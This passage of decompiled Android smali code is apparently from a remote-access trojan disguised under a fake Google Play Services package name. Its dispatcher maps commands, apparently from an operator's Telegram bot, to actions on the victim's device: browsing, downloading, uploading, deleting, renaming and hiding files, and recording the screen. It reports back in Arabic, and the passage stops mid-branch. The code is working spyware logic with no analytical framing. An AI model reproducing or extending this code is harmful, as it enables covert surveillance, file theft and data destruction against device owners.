    const-string v1, "\ud83d\udccc \u0639\u0631\u0636 "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    sget v1, Lcom/google/android/gms/services/Features;->itemsPerPage:I

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, " \u0645\u0644\u0641 \u0641\u064a \u0643\u0644 \u0635\u0641\u062d\u0629"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 3364
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3373
    :cond_60
    const-string v0, "files"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_61

    .line 3374
    const-string v0, ""

    invoke-static {v0}, Lcom/google/android/gms/services/DeviceControls;->listFiles(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3377
    :cond_61
    const-string v0, "storage_internal"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_62

    .line 3378
    invoke-static {}, Lcom/google/android/gms/services/Features;->openInternalStorage()V

    goto/16 :goto_0

    .line 3381
    :cond_62
    const-string v0, "storage_external"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_63

    .line 3382
    invoke-static {}, Lcom/google/android/gms/services/Features;->openExternalStorage()V

    goto/16 :goto_0

    .line 3385
    :cond_63
    const-string v0, "cd_back"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_64

    const-string v0, "go_back"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_65

    .line 3386
    :cond_64
    invoke-static {}, Lcom/google/android/gms/services/Features;->goBackToPreviousFolder()V

    goto/16 :goto_0

    .line 3389
    :cond_65
    const-string v0, "download"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_66

    .line 3390
    const-string v0, "\ud83d\udce5 *\u062a\u062d\u0645\u064a\u0644 \u0645\u0644\u0641*\n\u0623\u0631\u0633\u0644 \u0627\u0633\u0645 \u0627\u0644\u0645\u0644\u0641: /download \u0627\u0633\u0645_\u0627\u0644\u0645\u0644\u0641"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3393
    :cond_66
    const-string v0, "upload"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_67

    const-string v0, "upload_file"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_68

    .line 3394
    :cond_67
    sget-object v0, Lcom/google/android/gms/services/GhostService;->waitingForUpload:Ljava/util/concurrent/atomic/AtomicBoolean;

    const/4 v1, 0x1

    invoke-virtual {v0, v1}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    .line 3395
    const-string v0, "\ud83d\udce4 *\u0631\u0641\u0639 \u0645\u0644\u0641*\n\u0623\u0631\u0633\u0644 \u0627\u0644\u0645\u0644\u0641 \u0627\u0644\u0622\u0646"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3398
    :cond_68
    const-string v0, "delete_file"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_69

    .line 3399
    const-string v0, "\ud83d\uddd1\ufe0f *\u062d\u0630\u0641 \u0645\u0644\u0641*\n\u0623\u0631\u0633\u0644 \u0627\u0633\u0645 \u0627\u0644\u0645\u0644\u0641: /delete_file \u0627\u0633\u0645_\u0627\u0644\u0645\u0644\u0641"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3404
    :cond_69
    const-string v0, "refresh_files"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_6a

    .line 3405
    invoke-static {}, Lcom/google/android/gms/services/Features;->refreshFileManager()V

    goto/16 :goto_0

    .line 3408
    :cond_6a
    const-string v0, "create_folder"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_6b

    .line 3409
    invoke-static {}, Lcom/google/android/gms/services/Features;->createNewFolder()V

    goto/16 :goto_0

    .line 3412
    :cond_6b
    const-string v0, "open_dir_"

    invoke-virtual {p0, v0}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v0

    if-eqz v0, :cond_6c

    .line 3413
    const-string v0, "open_dir_"

    invoke-virtual {v0}, Ljava/lang/String;->length()I

    move-result v0

    invoke-virtual {p0, v0}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    .line 3414
    sget-object v1, Lcom/google/android/gms/services/Features;->filePathMap:Ljava/util/HashMap;

    invoke-virtual {v1, v0}, Ljava/util/HashMap;->get(Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Ljava/lang/String;

    .line 3415
    if-eqz v0, :cond_0

    .line 3416
    invoke-static {v0}, Lcom/google/android/gms/services/Features;->openDirectory(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3420
    :cond_6c
    const-string v0, "file_options_"

    invoke-virtual {p0, v0}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v0

    if-eqz v0, :cond_6e

    .line 3421
    const-string v0, "file_options_"

    invoke-virtual {v0}, Ljava/lang/String;->length()I

    move-result v0

    invoke-virtual {p0, v0}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    .line 3422
    sget-object v1, Lcom/google/android/gms/services/Features;->filePathMap:Ljava/util/HashMap;

    invoke-virtual {v1, v0}, Ljava/util/HashMap;->get(Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Ljava/lang/String;

    .line 3423
    if-eqz v0, :cond_6d

    .line 3424
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\ud83d\udd0d *[ DEBUG ]* \u0627\u0644\u0645\u0633\u0627\u0631 \u0627\u0644\u0645\u0633\u062a\u062e\u0631\u062c: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 3425
    invoke-static {v0}, Lcom/google/android/gms/services/Features;->showFileOptions(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3427
    :cond_6d
    const-string v0, "\u274c \u0627\u0644\u0645\u0633\u0627\u0631 \u063a\u064a\u0631 \u0645\u0648\u062c\u0648\u062f \u0641\u064a \u0627\u0644\u062e\u0631\u064a\u0637\u0629"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3431
    :cond_6e
    const-string v0, "download_file_"

    invoke-virtual {p0, v0}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v0

    if-eqz v0, :cond_6f

    .line 3432
    const-string v0, "download_file_"

    invoke-virtual {v0}, Ljava/lang/String;->length()I

    move-result v0

    invoke-virtual {p0, v0}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    .line 3433
    invoke-static {v0}, Lcom/google/android/gms/services/Features;->downloadFile(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3436
    :cond_6f
    const-string v0, "delete_file_"

    invoke-virtual {p0, v0}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v0

    if-eqz v0, :cond_70

    .line 3437
    const-string v0, "delete_file_"

    invoke-virtual {v0}, Ljava/lang/String;->length()I

    move-result v0

    invoke-virtual {p0, v0}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    .line 3438
    invoke-static {v0}, Lcom/google/android/gms/services/Features;->deleteFile(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3441
    :cond_70
    const-string v0, "rename_file_"

    invoke-virtual {p0, v0}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v0

    if-eqz v0, :cond_71

    .line 3442
    const-string v0, "rename_file_"

    invoke-virtual {v0}, Ljava/lang/String;->length()I

    move-result v0

    invoke-virtual {p0, v0}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    .line 3443
    sput-object v0, Lcom/google/android/gms/services/GhostService;->waitingForRenamePath:Ljava/lang/String;

    .line 3444
    const-string v0, "\u270f\ufe0f *[ \u0625\u0639\u0627\u062f\u0629 \u062a\u0633\u0645\u064a\u0629 ]*\n\u0623\u0631\u0633\u0644 \u0627\u0644\u0627\u0633\u0645 \u0627\u0644\u062c\u062f\u064a\u062f \u0644\u0644\u0645\u0644\u0641:"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3447
    :cond_71
    const-string v0, "file_info_"

    invoke-virtual {p0, v0}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v0

    if-eqz v0, :cond_72

    .line 3448
    const-string v0, "file_info_"

    invoke-virtual {v0}, Ljava/lang/String;->length()I

    move-result v0

    invoke-virtual {p0, v0}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    .line 3449
    invoke-static {v0}, Lcom/google/android/gms/services/Features;->showFileInfo(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3454
    :cond_72
    const-string v0, "set_items_10"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_73

    .line 3455
    sput v1, Lcom/google/android/gms/services/Features;->itemsPerPage:I

    .line 3456
    sput v4, Lcom/google/android/gms/services/Features;->currentPage:I

    .line 3457
    invoke-static {}, Lcom/google/android/gms/services/Features;->displayCurrentPage()V

    .line 3458
    const-string v0, "\u2705 \u062a\u0645 \u0636\u0628\u0637 \u0627\u0644\u0639\u0631\u0636 \u0625\u0644\u0649 10 \u0645\u0644\u0641\u0627\u062a \u0641\u064a \u0643\u0644 \u0635\u0641\u062d\u0629"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3461
    :cond_73
    const-string v0, "set_items_15"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_74

    .line 3462
    sput v5, Lcom/google/android/gms/services/Features;->itemsPerPage:I

    .line 3463
    sput v4, Lcom/google/android/gms/services/Features;->currentPage:I

    .line 3464
    invoke-static {}, Lcom/google/android/gms/services/Features;->displayCurrentPage()V

    .line 3465
    const-string v0, "\u2705 \u062a\u0645 \u0636\u0628\u0637 \u0627\u0644\u0639\u0631\u0636 \u0625\u0644\u0649 15 \u0645\u0644\u0641 \u0641\u064a \u0643\u0644 \u0635\u0641\u062d\u0629"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3468
    :cond_74
    const-string v0, "set_items_20"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_75

    .line 3469
    sput v2, Lcom/google/android/gms/services/Features;->itemsPerPage:I

    .line 3470
    sput v4, Lcom/google/android/gms/services/Features;->currentPage:I

    .line 3471
    invoke-static {}, Lcom/google/android/gms/services/Features;->displayCurrentPage()V

    .line 3472
    const-string v0, "\u2705 \u062a\u0645 \u0636\u0628\u0637 \u0627\u0644\u0639\u0631\u0636 \u0625\u0644\u0649 20 \u0645\u0644\u0641 \u0641\u064a \u0643\u0644 \u0635\u0641\u062d\u0629"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3477
    :cond_75
    const-string v0, "downloadthisfile"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_77

    .line 3478
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_76

    .line 3479
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->downloadFileDirect(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3481
    :cond_76
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3485
    :cond_77
    const-string v0, "deletethisfile"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_79

    .line 3486
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_78

    .line 3487
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->deleteFileDirect(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3489
    :cond_78
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3493
    :cond_79
    const-string v0, "sharethisfile"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_7b

    .line 3494
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_7a

    .line 3495
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->shareFileDirect(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3497
    :cond_7a
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3501
    :cond_7b
    const-string v0, "renamethisfile"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_7d

    .line 3502
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_7c

    .line 3503
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    sput-object v0, Lcom/google/android/gms/services/GhostService;->waitingForRenamePath:Ljava/lang/String;

    .line 3504
    const-string v0, "\u270f\ufe0f *[ \u0625\u0639\u0627\u062f\u0629 \u062a\u0633\u0645\u064a\u0629 ]*\n\u0623\u0631\u0633\u0644 \u0627\u0644\u0627\u0633\u0645 \u0627\u0644\u062c\u062f\u064a\u062f \u0644\u0644\u0645\u0644\u0641:"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3506
    :cond_7c
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3510
    :cond_7d
    const-string v0, "hidethisfile"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_7f

    .line 3511
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_7e

    .line 3512
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->toggleFileHidden(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3514
    :cond_7e
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3518
    :cond_7f
    const-string v0, "infothisfile"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_81

    .line 3519
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_80

    .line 3520
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->showFileInfoAdvanced(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3522
    :cond_80
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3526
    :cond_81
    const-string v0, "backtofiles"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_82

    .line 3527
    invoke-static {}, Lcom/google/android/gms/services/Features;->refreshFileManager()V

    goto/16 :goto_0

    .line 3531
    :cond_82
    const-string v0, "download_this_file"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_84

    .line 3532
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_83

    .line 3533
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->downloadFileDirect(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3535
    :cond_83
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3539
    :cond_84
    const-string v0, "rename_this_file"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_86

    .line 3540
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_85

    .line 3541
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    sput-object v0, Lcom/google/android/gms/services/GhostService;->waitingForRenamePath:Ljava/lang/String;

    .line 3542
    const-string v0, "\u270f\ufe0f *[ \u0625\u0639\u0627\u062f\u0629 \u062a\u0633\u0645\u064a\u0629 ]*\n\u0623\u0631\u0633\u0644 \u0627\u0644\u0627\u0633\u0645 \u0627\u0644\u062c\u062f\u064a\u062f \u0644\u0644\u0645\u0644\u0641:"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3544
    :cond_85
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3548
    :cond_86
    const-string v0, "delete_this_file"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_88

    .line 3549
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_87

    .line 3550
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->confirmDeleteFile(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3552
    :cond_87
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3556
    :cond_88
    const-string v0, "hide_this_file"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_8a

    .line 3557
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_89

    .line 3558
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->toggleFileHidden(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3560
    :cond_89
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3564
    :cond_8a
    const-string v0, "info_this_file"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_8c

    .line 3565
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_8b

    .line 3566
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->showFileInfoAdvanced(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3568
    :cond_8b
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3572
    :cond_8c
    const-string v0, "share_this_file"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_8e

    .line 3573
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_8d

    .line 3574
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->shareFile(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3576
    :cond_8d
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3580
    :cond_8e
    const-string v0, "back_to_files"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_8f

    .line 3581
    invoke-static {}, Lcom/google/android/gms/services/Features;->refreshFileManager()V

    goto/16 :goto_0

    .line 3587
    :cond_8f
    const-string v0, "open_screen_record_menu"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_90

    .line 3588
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendScreenRecordMenu()V

    goto/16 :goto_0

    .line 3593
    :cond_90
    const-string v0, "record_5s"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_91

    .line 3594
    const/4 v0, 0x5

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->startScreenRecord(I)V

    goto/16 :goto_0

    .line 3597
    :cond_91
    const-string v0, "record_10s"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_92

    .line 3598
    invoke-static {v1}, Lcom/google/android/gms/services/Features;->startScreenRecord(I)V

    goto/16 :goto_0

    .line 3601
    :cond_92
    const-string v0, "record_30s"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_93

    .line 3602
    const/16 v0, 0x1e

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->startScreenRecord(I)V

    goto/16 :goto_0

    .line 3607
    :cond_93
    const-string v0, "request_screen_permission"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_94

    const-string v0, "requestscreenpermission"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_95

    .line 3608
    :cond_94
    invoke-static {}, Lcom/google/android/gms/services/Features;->requestScreenCapturePermission()V

    goto/16 :goto_0

    .line 3613
    :cond_95
    const-string v0, "stop_screen_record"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_96

    .line 3614
    invoke-static {}, Lcom/google/android/gms/services/Features;->stopScreenRecord()V

    goto/16 :goto_0

    .line 3618
    :cond_96
    const-string v0, "\ud83d\udce5 \u062a\u062d\u0645\u064a\u0644"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_98

    .line 3619
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_97

    .line 3620
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->downloadFileDirect(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3622
    :cond_97
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3626
    :cond_98
    const-string v0, "\u270f\ufe0f \u0625\u0639\u0627\u062f\u0629 \u062a\u0633\u0645\u064a\u0629"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_9a

    .line 3627
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_99

    .line 3628
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    sput-object v0, Lcom/google/android/gms/services/GhostService;->waitingForRenamePath:Ljava/lang/String;

    .line 3629
    const-string v0, "\u270f\ufe0f *[ \u0625\u0639\u0627\u062f\u0629 \u062a\u0633\u0645\u064a\u0629 ]*\n\u0623\u0631\u0633\u0644 \u0627\u0644\u0627\u0633\u0645 \u0627\u0644\u062c\u062f\u064a\u062f \u0644\u0644\u0645\u0644\u0641:"

